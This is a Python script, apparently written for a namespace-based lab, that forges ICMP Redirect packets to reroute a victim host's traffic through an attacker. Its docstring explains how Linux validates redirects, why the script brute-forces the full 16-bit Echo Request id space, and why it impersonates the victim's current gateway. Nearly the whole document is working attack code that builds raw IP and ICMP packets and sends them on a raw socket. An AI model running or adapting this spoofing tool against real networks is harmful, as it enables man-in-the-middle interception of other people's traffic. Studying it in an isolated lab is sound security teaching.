#!/usr/bin/env python3
"""
Phase 2 -- controlled ICMP Redirect demonstration (Type 5, Code 1).

In one terminal, start a ping that stays open long enough to attack (a
single-shot ping closes its socket before the brute force below can land):
  sudo ip netns exec victim ping -i 0.5 10.0.0.5

While that is running, in another terminal:
  sudo ip netns exec attacker python3 icmp_redirect_corrected.py

Then verify the victim's route:
  sudo ip netns exec victim ip route get 10.0.0.5

Important: receiving a Redirect packet does not guarantee that the victim
accepts it; the routing table is the actual success criterion.

This script does not sniff for the victim's real traffic before attacking.
br0 in this lab is a normal MAC-learning Linux bridge, not a hub: once the
victim ARPs for R1, the bridge learns R1's port and all subsequent victim->R1
unicast frames -- including the actual Echo Request to REMOTE_IP -- are
switched only to R1's port, never reaching the attacker's interface. Sniffing
for that traffic here would simply never fire.

A single guessed quoted datagram is not enough either. Linux only installs
the route change for a redirect whose quoted packet is itself an ICMP Echo
Request if it can match that quoted Echo Request's ICMP id to a socket that
is *currently open* on the victim (net/ipv4/ping.c: ping_err() calls
ping_lookup() by id; ipv4_sk_redirect() -- which actually updates the route
-- only runs if a matching socket is found). The victim's ping process picks
that id itself, so the attacker cannot know it in advance. This script
therefore brute-forces the full 16-bit id space while the victim's ping is
running, so that whichever forged Redirect happens to match the real id
lands while that socket is still open. This is the realistic shape of this
attack: like blind TCP injection needing to guess a sequence number/port,
blind ICMP redirect spoofing against a ping needs to guess this id.

The forged Redirect's outer source impersonates R2, not R1. A Redirect is
only accepted if its claimed source equals the victim's *current* gateway
for the destination (Linux compares against rt->rt_gw4, not just "the
configured default gateway"), and in this topology R1 sends its own
legitimate Redirect for this exact destination within the first RTT --
almost always before this script's brute force can land. By the time any
forged packet is processed, the victim has therefore already switched to
R2, so impersonating R1 is rejected as stale; impersonating R2 (the gateway
the victim will actually be using for nearly this entire attack window)
succeeds instead, and R1's own subsequent Redirects then get rejected the
same way ours would have.
"""

import socket
import struct

VICTIM_IP = "192.168.1.10"
GATEWAY_IP = "192.168.1.2"   # R2: the victim's gateway *after* R1's own redirect, impersonated below
ATTACKER_IP = "192.168.1.66" # proposed next hop
REMOTE_IP = "10.0.0.5"

# Building 65536 packets through scapy's object model takes well over a
# minute -- far longer than a ping stays open -- so this packs raw bytes and
# a manual checksum directly instead.


def checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


def ip_header(src: str, dst: str, total_len: int, proto: int) -> bytes:
    fields = (0x45, 0, total_len, 1, 0, 64, proto, 0,
              socket.inet_aton(src), socket.inet_aton(dst))
    packed = struct.pack("!BBHHHBBH4s4s", *fields)
    chksum = checksum(packed)
    return struct.pack("!BBHHHBBH4s4s", *fields[:7], chksum, *fields[8:])


def build_redirect(icmp_id: int) -> bytes:
    # RFC 792 redirect payload: original IP header + first 8 payload bytes.
    quoted_ip = ip_header(VICTIM_IP, REMOTE_IP, 28, socket.IPPROTO_ICMP)
    quoted_icmp_noseq = struct.pack("!BBHHH", 8, 0, 0, icmp_id, 1)
    quoted_icmp = struct.pack("!BBHHH", 8, 0, checksum(quoted_icmp_noseq), icmp_id, 1)
    quoted = quoted_ip + quoted_icmp

    body_nochk = struct.pack("!BBH4s", 5, 1, 0, socket.inet_aton(ATTACKER_IP)) + quoted
    icmp_chksum = checksum(body_nochk)
    outer_icmp = struct.pack("!BBH4s", 5, 1, icmp_chksum, socket.inet_aton(ATTACKER_IP)) + quoted

    outer_ip = ip_header(GATEWAY_IP, VICTIM_IP, 20 + len(outer_icmp), socket.IPPROTO_ICMP)
    return outer_ip + outer_icmp


def main() -> None:
    print("[*] Redirect packet fields:")
    print(f"    outer src      = {GATEWAY_IP}")
    print(f"    outer dst      = {VICTIM_IP}")
    print("    ICMP type      = 5")
    print("    ICMP code      = 1")
    print(f"    gateway field  = {ATTACKER_IP}")
    print(f"    redirected dst = {REMOTE_IP}")
    print("[*] brute-forcing quoted Echo Request id (0-65535)...")

    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    for icmp_id in range(65536):
        sock.sendto(build_redirect(icmp_id), (VICTIM_IP, 0))

    print("[+] forged ICMP Redirects transmitted inside the lab")


if __name__ == "__main__":
    main()
